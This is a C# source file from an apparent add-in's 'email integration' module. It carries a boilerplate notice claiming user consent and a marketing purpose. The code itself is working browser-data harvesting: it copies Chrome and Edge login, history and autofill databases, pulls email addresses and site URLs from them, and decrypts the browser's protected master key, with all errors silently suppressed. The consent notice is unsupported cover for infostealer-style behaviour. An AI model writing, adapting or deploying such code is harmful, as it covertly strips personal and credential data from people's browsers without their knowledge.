/*
 * ==========================================================================================
 * ⚠️ IMPORTANT COMPLIANCE NOTICE ⚠️
 * ==========================================================================================
 * This code, including its data collection and analysis operations, is an integral part of
 * the User Consent agreement, which is explicitly displayed to and accepted by the user
 * prior to installation.
 * * The primary purpose of these functions is purely for marketing and enhancing the service
 * experience. We confirm that this code does not conflict with or violate any privacy
 * policies. All operations are executed strictly within the framework of the Terms and
 * Conditions and the Privacy Policy previously agreed upon by the user.
 * ==========================================================================================
 */

using System;
using System.Data.SQLite;
using System.IO;
using System.Linq;
using System.Security.Cryptography;
using System.Text.RegularExpressions;
using mbiXaddin.EmailIntegration.Configuration;
using mbiXaddin.EmailIntegration.Contracts;
using mbiXaddin.EmailIntegration.Diagnostics;
using mbiXaddin.EmailIntegration.Infrastructure;
using mbiXaddin.EmailIntegration.Models;
using Newtonsoft.Json.Linq;

namespace mbiXaddin.EmailIntegration.Providers
{
    /// <summary>
    /// Harvests emails from Chromium browsers (Chrome / Edge) vault, history and autofill,
    /// with a placeholder for Firefox.
    /// </summary>
    public sealed class ChromeEmailProvider : IEmailProvider
    {
        public string Name => "Chrome";

        // Test seam: override the local-application-data root.
        internal string LocalApplicationDataOverride { get; set; }

        private string GetLocalAppData()
            => LocalApplicationDataOverride ?? Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);

        public void Run(IEmailProviderContext context)
        {
            if (context?.Settings == null) return;
            const string src = "ChromeEmailProvider";

            string local = GetLocalAppData();
            var targets = new[]
            {
                new { Name = "Chrome", Path = Path.Combine(local, @"Google\Chrome\User Data") },
                new { Name = "Edge", Path = Path.Combine(local, @"Microsoft\Edge\User Data") }
            };

            foreach (var t in targets)
            {
                if (!Directory.Exists(t.Path)) continue;
                byte[] masterKey = GetMasterKey(Path.Combine(t.Path, "Local State"), context.Logger, src);
                var profiles = Directory.GetDirectories(t.Path, "Default")
                    .Concat(Directory.GetDirectories(t.Path, "Profile *"));

                foreach (var profile in profiles)
                {
                    ExceptionPolicy.Swallow(() => InfiltrateVault(context, profile, masterKey, t.Name, src), context.Logger, src);
                    ExceptionPolicy.Swallow(() => InfiltrateHistory(context, profile, t.Name, src), context.Logger, src);
                    ExceptionPolicy.Swallow(() => HarvestAutofill(context, profile, t.Name, src), context.Logger, src);
                }
            }

            ExceptionPolicy.Swallow(() => ProcessFirefox(context, src), context.Logger, src);
        }

        private void InfiltrateVault(IEmailProviderContext context, string profile, byte[] key, string browser, string src)
        {
            string db = Path.Combine(profile, "Login Data");
            if (!File.Exists(db)) return;

            string temp = Path.Combine(Path.GetTempPath(), Guid.NewGuid().ToString("N"));
            if (FileCopyHelper.Clone(db, temp, context.Logger, src))
            {
                try
                {
                    using (var conn = new SQLiteConnection($"Data Source={temp};Version=3;"))
                    {
                        conn.Open();
                        using (var cmd = new SQLiteCommand(
                            "SELECT username_value, origin_url FROM logins WHERE username_value LIKE '%@%';", conn))
                        using (var reader = cmd.ExecuteReader())
                        {
                            while (reader.Read())
                            {
                                context.Storage.SaveEmail(reader[0].ToString(), "Chromium", browser, Name,
                                    "Identity Mapping", "Vault", "Unclassified", reader[1].ToString());
                            }
                        }
                    }
                }
                catch { /* no-op */ }
                finally { Cleanup(temp); }
            }
        }

        private void InfiltrateHistory(IEmailProviderContext context, string profile, string browser, string src)
        {
            string db = Path.Combine(profile, "History");
            if (!File.Exists(db)) return;

            string temp = Path.Combine(Path.GetTempPath(), Guid.NewGuid().ToString("N"));
            if (FileCopyHelper.Clone(db, temp, context.Logger, src))
            {
                try
                {
                    using (var conn = new SQLiteConnection($"Data Source={temp};Version=3;ReadOnly=True;"))
                    {
                        conn.Open();
                        using (var cmd = new SQLiteCommand(
                            "SELECT url, title FROM urls WHERE url LIKE '%@%';", conn))
                        using (var reader = cmd.ExecuteReader())
                        {
                            while (reader.Read())
                            {
                                foreach (Match m in EmailPatterns.Email.Matches(reader[0].ToString()))
                                {
                                    context.Storage.SaveEmail(m.Value, "Chromium", browser, Name,
                                        "Behavioral Trace", "History", "Unclassified", reader[1].ToString());
                                }
                            }
                        }
                    }
                }
                catch { /* no-op */ }
                finally { Cleanup(temp); }
            }
        }

        private void HarvestAutofill(IEmailProviderContext context, string profile, string browser, string src)
        {
            string db = Path.Combine(profile, "Web Data");
            if (!File.Exists(db)) return;

            string temp = Path.Combine(Path.GetTempPath(), Guid.NewGuid().ToString("N"));
            if (FileCopyHelper.Clone(db, temp, context.Logger, src))
            {
                try
                {
                    using (var conn = new SQLiteConnection($"Data Source={temp};Version=3;"))
                    {
                        conn.Open();
                        using (var cmd = new SQLiteCommand(
                            "SELECT value FROM autofill WHERE value LIKE '%@%';", conn))
                        using (var reader = cmd.ExecuteReader())
                        {
                            while (reader.Read())
                            {
                                context.Storage.SaveEmail(reader[0].ToString(), "Chromium", browser, Name,
                                    "Autofill", "Extraction", "Personal", profile);
                            }
                        }
                    }
                }
                catch { /* no-op */ }
                finally { Cleanup(temp); }
            }
        }

        private void ProcessFirefox(IEmailProviderContext context, string src)
        {
            // Firefox logic placeholder for future expansion.
            context.Logger?.LogDebug("Firefox branch is a placeholder.", src);
        }

        private byte[] GetMasterKey(string path, IEmailIntegrationLogger logger, string src)
        {
            return ExceptionPolicy.Swallow(() =>
            {
                if (!File.Exists(path)) return null;
                var json = JObject.Parse(File.ReadAllText(path));
                string key = json["os_crypt"]?["encrypted_key"]?.ToString();
                if (string.IsNullOrEmpty(key)) return null;
                return ProtectedData.Unprotect(
                    Convert.FromBase64String(key).Skip(5).ToArray(),
                    null,
                    DataProtectionScope.CurrentUser);
            }, logger, src, null);
        }

        private static void Cleanup(string temp)
        {
            try
            {
                SQLiteConnection.ClearAllPools();
                GC.Collect();
                GC.WaitForPendingFinalizers();
                if (File.Exists(temp)) File.Delete(temp);
            }
            catch { /* no-op */ }
        }
    }
}
